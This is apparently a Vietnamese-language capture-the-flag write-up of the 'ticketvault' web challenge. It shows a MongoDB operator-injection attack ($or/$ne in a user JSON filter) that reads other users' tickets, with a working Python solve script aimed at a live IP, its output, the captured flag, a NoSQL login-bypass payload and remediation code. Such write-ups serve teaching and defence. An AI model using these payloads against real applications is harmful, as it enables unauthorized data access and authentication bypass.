---
title: "ticketvault"
ctf_event: "Africa_battleCTF_2026_Qualifier"
category: "web"
difficulty: "Easy"
points: 30
date: "2026-10-05"
operator: "r00tK1ngX"
flag: "CTF{a1428a3ae5db7d74d6c6d1eab1c6296f}"
tags: [web, nosql-injection, mongodb, bola, express]
---

# 🚩 [WRITEUP] ticketvault (WEB) — 30 pts

## 01. TỔNG QUAN TÁC CHIẾN (EXECUTIVE SUMMARY)
> **NoSQL operator injection (MongoDB) → BOLA / broken object-level authorization.**
- **Mục tiêu**: portal "TicketVault"; mỗi user chỉ thấy ticket của mình, ticket của `admin` chứa post-mortem có token khôi phục (flag).
- **Lỗ hổng chính**: tham số `filter` (JSON do người dùng nhập) bị **merge thẳng** vào filter phân quyền `{owner: req.session.username}` → toán tử `$or` / `$ne` sống sót → đọc chéo tenant.
- **Kết quả**: `GET /tickets/search?filter={"$or":[{"owner":{"$ne":"<me>"}}]}` → đổ toàn bộ ticket, flag nằm trong ticket của `admin`.

---

## 02. TRINH SÁT & MỔ XẺ MÃ NGUỒN (RECON & ROOT CAUSE ANALYSIS)
### A. Triage Ban Đầu (File & HTTP Probing)
```bash
curl -s -i http://144.217.91.111:3001/login | head -20
# Server: nginx/1.27.5 | X-Powered-By: Express  → Node.js + Express + EJS
cat src/package.json    # express@4.18.2, express-session@1.17.3, mongodb@5.7.0, ejs@3.1.9
```
Bản đồ route (từ `src/server.js`):

| Route | Auth | Ghi chú |
| :--- | :--- | :--- |
| `POST /register` | — | `insertOne({username, password})` **plaintext**, set session luôn |
| `GET /tickets` | ✔ | `find({ owner: req.session.username })` — scoped ĐÚNG |
| `POST /tickets` | ✔ | `subject` ≤ 200, `content` ≤ 2000 |
| `GET /tickets/search` | ✔ | ⚠️ **ĐIỂM GÃY** — `buildScopedFilter(req)` |

### B. Mổ Xẻ Điểm Gãy Mã Nguồn / Logic
```js
// src/server.js:89-94
app.get('/tickets/search', requireAuth, async (req, res) => {
  const db = getDb();
  const filter = buildScopedFilter(req);          // user-controlled JSON trộn vào đây
  const tickets = await db.collection('tickets').find(filter).toArray();
  res.render('tickets', { tickets, username: req.session.username, q: req.query.q || '' });
});
```
```html
<!-- views/tickets.ejs render ra -->
<details>
  <summary>Advanced filter (JSON, power users)</summary>
  <input type="text" name="filter" placeholder='{"subject": "printer"}'>
</details>
```
- **Cơ chế lỗi**: `buildScopedFilter()` parse `filter` → merge cùng `{owner: <me>}` ở tầng *document* (không sanitize key).
  MongoDB diễn giải mọi key bắt đầu bằng `$` là **operator**, nên `$or` bỏ qua nhánh scoping và `$ne`/`$regex` khớp owner bất kỳ.
  Đây là biến thể kinh điển **NoSQL injection → BOLA (OWASP API1:2023)**.

---

## 03. TƯ DUY NGƯỜI RA ĐỀ (CHALLENGE AUTHOR MINDSET & INTENT)
> *Tác giả (không ghi attribution) thiết kế bài 30 pts theo kiểu "dẫn đường bằng UI".*

- 🎯 **Ý đồ cốt lõi**: dùng **MongoDB** (không phải SQL) để buộc người chơi nhớ lại lớp lỗi **NoSQL operator injection** —
  thứ nhiều người tưởng "NoSQL thì không inject". Kèm đó là bài học **authorization phải được sinh ở server, không dựa vào input client**.
- 🧱 **Thiết kế dẫn đường**: form ghi rõ *“Advanced filter (JSON, power users)”* — một biển chỉ đường hợp pháp để bài không quá khó.
- 🕳️ **Bẫy tâm lý & Rabbit Holes**:
  - **Password plaintext + login bằng form** → mời gọi NoSQL auth bypass ở `/login` (`{"username":"admin","password":{"$ne":null}}`). Bẫy phụ: kể cả bypass cũng không đọc được ticket của admin (đường đúng là `/tickets/search`).
  - **Stored XSS**: `subject`/`content` render ra HTML; trong DB thật sự có ticket `"<script>alert(1)</script>"` của đội khác → xác nhận nhiều người đã đâm vào hướng XSS; EJS escape đúng nên vô dụng.
  - **`/files/<uuid>/<name>?token=...`**: thử path-swap để lấy `db.js`, `utils/ticketFilter.js`, `views/*.ejs` → **404** (mỗi upload có uuid riêng).
- ⚡ **Intended solve vs unintended**: đúng intended — khai thác đúng hàm `buildScopedFilter`, không có lỗi ngoài dự kiến.

---

## 04. QUY TRÌNH KHAI THÁC CHI TIẾT (STEP-BY-STEP EXPLOITATION)
1. **Bước 1 — có session**: `POST /register` với username random (`op_5n658i5g`) → server set `req.session.username`, không cần verify email.
2. **Bước 2 — tạo dữ liệu hợp lệ**: `POST /tickets` (subject/content) để chứng minh luồng bình thường.
3. **Bước 3 — bẻ scope**: `GET /tickets/search?filter={"$or":[{"owner":{"$ne":"<me>"}}]}`.
4. **Bước 4 — bóc flag**: regex `CTF\{[^}]+\}` trên response.

### 💻 PoC / Exploit Script Hoàn Chỉnh
```python
# Xem ./solve.py — bản chạy thật, output dưới đây
import json, requests, random, string, re
BASE = "http://144.217.91.111:3001"
s = requests.Session()
u = "op_" + "".join(random.choices(string.ascii_lowercase + string.digits, k=8))
s.post(f"{BASE}/register", data={"username": u, "password": "P@ssw0rd-x"})
s.post(f"{BASE}/tickets",  data={"subject": "recon", "content": "marker"})
r = s.get(f"{BASE}/tickets/search", params={"filter": json.dumps({"$or": [{"owner": {"$ne": u}}]})})
print(re.search(r"CTF\{[^}]+\}", r.text).group(0))
```

Output thật (2026-10-05, live):
```
[>>] payload #1: filter={"$or":[{"owner":{"$ne":"op_5n658i5g"}}]}
[i] HTTP 200 / 27658 bytes
    <strong>Root cause analysis - incident 2024-03</strong>
    <div class="owner">owner: admin</div>
    <p>Postmortem notes for the March incident. Access recovery token: CTF{a1428a3ae5db7d74d6c6d1eab1c6296f}</p>
    (kèm ticket của alice, bob, testuser123, zy0ud, a, alice_probe_73, geo10205, uosbyaxvnma, ...)
```

---

## 05. CHIẾN LỢI PHẨM & CỜ ĐÃ CHIẾM ĐOẠT (FLAG CAPTURE)
```text
CTF{a1428a3ae5db7d74d6c6d1eab1c6296f}
# Xác minh: POST /api/v1/challenges/attempt {"challenge_id":11,...} → status: correct
#           solved_by_me: true | value 100 → 30 (dynamic, decay 2, min 30)
```

---

## 06. KIẾN THỨC VÀ BÀI HỌC RÚT RA (KEY TAKEAWAYS & LESSONS LEARNED)
- 🧠 **Kỹ thuật**: NoSQL operator injection để phá scope `{owner: ...}` (`$or`/`$ne`/`$regex`); phân biệt rõ *data* vs *operator*.
- 🛠️ **Script**: `solve.py` tái sử dụng được cho mọi bài "JSON filter người dùng nhập + MongoDB".
- ⚠️ **Sai lầm & thời gian lãng phí**: thử tải `db.js`/`utils/*` qua path-swap CTFd (404, ~5 phút) — không cần thiết vì `server.js` đã đủ.

---

## 07. GÓC NHÌN PHÒNG THỦ (REMEDIATION & SECURE DESIGN)
```js
// ❌ SAI
const filter = { ...{ owner: req.session.username }, ...JSON.parse(req.query.filter) };

// ✅ ĐÚNG: allowlist key + cấm key "$"/"."/"__proto__" + khoá tenant bằng $and ngoài cùng
function safeFilter(raw, owner) {
  const doc = typeof raw === 'string' ? JSON.parse(raw) : (raw || {});
  const clean = {};
  for (const [k, v] of Object.entries(doc)) {
    if (k.startsWith('$') || k.includes('.') || k === '__proto__') continue;
    if (['subject', 'content'].includes(k) && typeof v === 'string') clean[k] = v;
  }
  return { $and: [{ owner }, clean] };
}
```
- 🛡️ Vá triệt để: **không bao giờ merge filter của user ngang hàng với filter phân quyền**; tenant phải là nhánh `$and` ngoài cùng.
- 🔒 Defense-in-depth: schema validation (zod/joi), tắt `$where`/`$expr`, hash password bằng bcrypt/argon2, thêm test tự động cho case `$`-key.
